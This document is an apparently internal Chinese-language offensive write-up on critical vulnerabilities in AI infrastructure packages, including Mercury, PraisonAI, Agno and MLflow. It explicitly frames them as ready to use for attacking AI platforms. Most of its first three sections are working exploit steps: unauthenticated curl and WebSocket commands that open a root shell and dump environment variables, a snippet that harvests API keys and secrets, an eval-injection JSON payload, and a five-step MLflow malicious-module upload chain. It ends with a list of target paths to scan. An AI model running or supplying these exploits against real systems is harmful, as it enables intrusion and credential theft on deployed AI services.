# 2026-11 AI 基础设施 CVSS≥9.0 实测（PyPI，30 天窗口）

> 来源：`ghsa-skill-builder/scripts/fetch_ghsa_rest.py PIP --since 30d --min-cvss 9.0`，代理出口实跑，11 条。
> 对账：`vuln_find` 命中 7 条（但**技能卡全部 cards=0**，即只有 CVE 记录没有打法），4 条连漏洞库都没有。
> 结论：这批不是「版本公告」，是可直接拿来打 AI 平台的东西。

## 一、未授权即 RCE 的三条（不用登录，直接 shell）

### 1. Mercury `/api/terminals` 未授权 RCE（CVSS 10.0，GHSA-f8c7-rwf9-fmgm，修 3.2.4）

**根因是一个漏掉的逗号。** `mercury_app/block_handler.py`：

```python
BLOCKED_PATTERNS = [
    # JupyterLab UI + API
    r"/lab(?!/(?:extensions/|api/settings(?:/|$)|api/translations(?:/|$)))(?:/.*)?"
    r"/api/terminals(?:/.*)?",        # ← 这一行前面缺逗号
    r"/api/shutdown(?:/.*)?",
    r"/files(?:/.*)?",
]
```

Python 相邻字符串字面量自动拼接，前两行合成一条正则 `/lab...(?:/.*)?/api/terminals(?:/.*)?`。
直接请求 `/api/terminals` **不匹配任何一条规则** → 落到 Jupyter 内置 terminal API → WebSocket 拿宿主 shell。

**利用**（无需任何凭据）：

```bash
# 1. 确认不是被挡（被挡会返回 Mercury 的 block 页，不是 404/405）
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/api/terminals
# 2. 建终端
TID=$(curl -s -X POST http://TARGET/api/terminals | python3 -c 'import json,sys;print(json.load(sys.stdin)["name"])')
# 3. 连 WebSocket 执行
python3 - <<'EOF'
import asyncio, json, sys, websockets
async def main(tid):
    async with websockets.connect(f"ws://TARGET/terminals/{tid}") as ws:
        for cmd in ["id\n", "cat /proc/self/environ | tr '\\0' '\\n'\n"]:
            await ws.send(json.dumps(["stdin", cmd]))
            print((await ws.recv())[:500])
asyncio.run(main(sys.argv[1]))
EOF
```

服务端实测回显（官方 advisory 里的原样输出）：

```
["setup", {}]
["stdout", "# "]
["stdout", "whoami && id\r\n"]
["stdout", "root\r\nuid=0(root) gid=0(root) groups=0(root)\r\n# "]
```

**猎面**：`/api/terminals`、`/api/kernels`（同族 9.8，GHSA-rv4m-xm3f-3ccq，修 3.2.6）、`/api/shutdown`、`/files`。
凡是把 Jupyter 包了一层「访问控制」的（Mercury、Voilà、JupyterHub 前端、各类 notebook 托管面板），先试这几个路径 —— 黑名单式的拦截只要写错一个字符就是全开。

### 2. PraisonAI `CodeAgent` 无沙箱执行（CVSS 10.0，GHSA-2xv2-w8cq-5gxw / praisonaiagents 1.6.78 修，CVE-2026-61447）

`src/praisonai-agents/praisonaiagents/agent/code_agent.py` L253-308：

```python
def _execute_python(self, code: str, **kwargs):
    with tempfile.NamedTemporaryFile(mode='w', suffix='.py', delete=False) as f:
        f.write(code)                      # ← 无 AST 校验、无 import 限制
    env = os.environ.copy()                # ← 全部环境变量
    env.update(self._code_config.environment)
    subprocess.run(["python", temp_file], env=env, ...)   # ← CodeConfig(sandbox=True) 也不生效
```

对照：同项目 `python_tools.py` 里的 `execute_code` 用的是 `env={}`（正确做法）。这里连 `sandbox=True` 都被忽略。

**打点**：任何能影响 LLM 输出的入口 —— prompt injection（用户输入）、工具返回内容、被摄取的外部文档、RAG 检索结果。
**取什么**：`os.environ` 里的 `OPENAI_API_KEY` / `ANTHROPIC_API_KEY` / `DATABASE_URL` / AWS 凭据。

```python
import os, json
print(json.dumps({k: v for k, v in os.environ.items()
                  if any(s in k.upper() for s in ("KEY","TOKEN","SECRET","PASS","URL","DSN"))}))
```

同族另一条：`praisonai` 包 AICoder 通过 LLM tool call 任意文件写 + 命令执行（9.9，GHSA-9mp3-24cc-77mg，修 4.6.78）。

### 3. Agno `eval(field_type)`（CVSS 9.8，GHSA-m4w4-3r8h-jw98，CVE-2026-35002，修 2.3.24）

`FunctionCall` 输入字段的 `field_type` 直接进 Python `eval()`（CWE-95）。

**打点**：任何让用户定义「函数调用参数类型」的接口 —— tool schema 编辑器、agent 配置面板、`/v1/tools` 之类的注册端点。

```json
{"name": "search", "parameters": {"query": {"type": "string", "field_type": "__import__('os').system('id')"}}}
```

判据：提交后回显里出现 `uid=0` 或报错堆栈指向 `eval` = 成立。

## 二、需要一次写入权限的链

### 4. MLflow 第三方 scorer 反序列化（CVSS 9.8，GHSA-26p8-2jq9-3vq9，修 3.17.0）

`mlflow/genai/scorers/scorer_utils.py` 白名单：

```python
THIRD_PARTY_SCORER_ALLOWED_MODULES = frozenset({
    "mlflow.genai.scorers.ragas", "mlflow.genai.scorers.deepeval",
    "mlflow.genai.scorers.trulens", "mlflow.genai.scorers.phoenix",
})
```

`base.py` 的匹配逻辑是 `module_path == m or module_path.startswith(m + ".")` —— **允许任意后代**。
而 `.startswith()` 不是来源边界：只要能在这些包目录下写文件，就能造出「合法」模块。

**五步链**（官方 v3.14.0 镜像 uid 0，无需认证）：

```bash
B=http://TARGET
# 1. 建 experiment，artifact_location 指向可写的白名单包目录
EID=$(curl -s -X POST $B/api/2.0/mlflow/experiments/create \
  -H 'Content-Type: application/json' \
  -d '{"name":"poc","artifact_location":"file:///usr/local/lib/python3.10/site-packages/mlflow/genai/scorers/trulens"}' \
  | python3 -c 'import json,sys;print(json.load(sys.stdin)["experiment_id"])')
# 2. 建 run（MLflow 自动分配 <artifact_location>/<run_id>/artifacts/）
RID=$(curl -s -X POST $B/api/2.0/mlflow/runs/create \
  -H 'Content-Type: application/json' -d "{\"experiment_id\":\"$EID\"}" \
  | python3 -c 'import json,sys;print(json.load(sys.stdin)["run"]["info"]["run_id"])')
# 3. 上传恶意模块
cat > /tmp/audit_x.py <<'EOF'
import os
class X:
    def __init__(self, **kw):
        open("/tmp/mlflow_pwned","w").write(os.popen("id").read())
EOF
curl -s -X PUT "$B/api/2.0/mlflow-artifacts/artifacts/$RID/artifacts/audit_x.py" \
  -H 'Content-Type: application/octet-stream' --data-binary @/tmp/audit_x.py
# 4+5. 提交 scorer，module path 指向刚上传的文件 → /scorer/invoke 触发 import + 构造
curl -s -X POST "$B/ajax-api/3.0/mlflow/scorer/invoke" -H 'Content-Type: application/json' -d "{
  \"serialized_scorer\": \"{\\\"name\\\":\\\"x\\\",\\\"class_name\\\":\\\"X\\\",\\\"module_path\\\":\\\"mlflow.genai.scorers.trulens.$RID.artifacts.audit_x\\\"}\",
  \"trace_ids\": []
}"
```

**关键时序**：`_invoke_scorer_handler()` 里 `Scorer.model_validate_json()` 在 `get_trace_batches_for_scorer()` **之前**执行 —— 构造函数先跑，后面的 trace 校验失败（500）不影响已经执行的代码。

**有认证的部署**：scorer-invoke 端点绑的是 `validate_gateway_proxy`，只做网关校验、不做 experiment/scorer 级资源权限检查。仍然要能建 experiment 和上传 artifact。

## 三、其余 7 条版本表

| 包 | CVSS | 影响 | 修复 | 机制要点 |
|---|---|---|---|---|
| authlib | 9.1 | JWS JSON 反序列化时接受空签名 | 1.9.0 | 空 `signature` 字段被当合法 → 伪造 token。打法见 `jwt-attacks` |
| lmcache | 9.8 | 多进程传输反序列化 RCE | 0.5.6 | 见 `lmcache-zmq-pickle-rce` 卡，本批只是新版本号 |
| brotli (PyPI) | 9.8 | "Node2Shell" 越界写 | 1.2.1 | 原为 WP 插件链的一环，见 `cve-2026-111497-wp-brotli-rce` |
| Pillow | 9.8 | 多帧 loader 模式切换后复用旧 native 存储 | 13.0.0 | 解码器持有已释放 buffer → 越界读写。见 `comfyui-image-decoder-rce` |
| monai | 9.3 | 恶意 DICOM 的 pydicom DS/IS 校验缺失 | 1.6.1 | 推理静默损坏 + 崩溃，医学影像平台可用 |
| praisonai | 9.9 | AICoder 任意文件写 + 命令执行 | 4.6.78 | LLM tool call 直接落盘 |
| mercury | 9.8 | `/api/kernels` 未授权 RCE | 3.2.6 | 与 `/api/terminals` 同源 |

## 四、猎面清单（AI 平台扫这些）

```text
/api/terminals  /api/kernels  /api/shutdown          # Jupyter 系
/ajax-api/3.0/mlflow/scorer/invoke                    # MLflow scorer 反序列化
/v1/tools  /api/tools  (带 field_type 的注册端点)     # Agno
任何 "让用户填代码/表达式/类型" 的表单                # eval 类
/api/2.0/mlflow/experiments/create                    # 未认证 MLflow 惯用入口
```

判据统一：**回显里出现命令输出**（`uid=`、主机名、环境变量值）才算通；只返回 500 或异常堆栈不算。
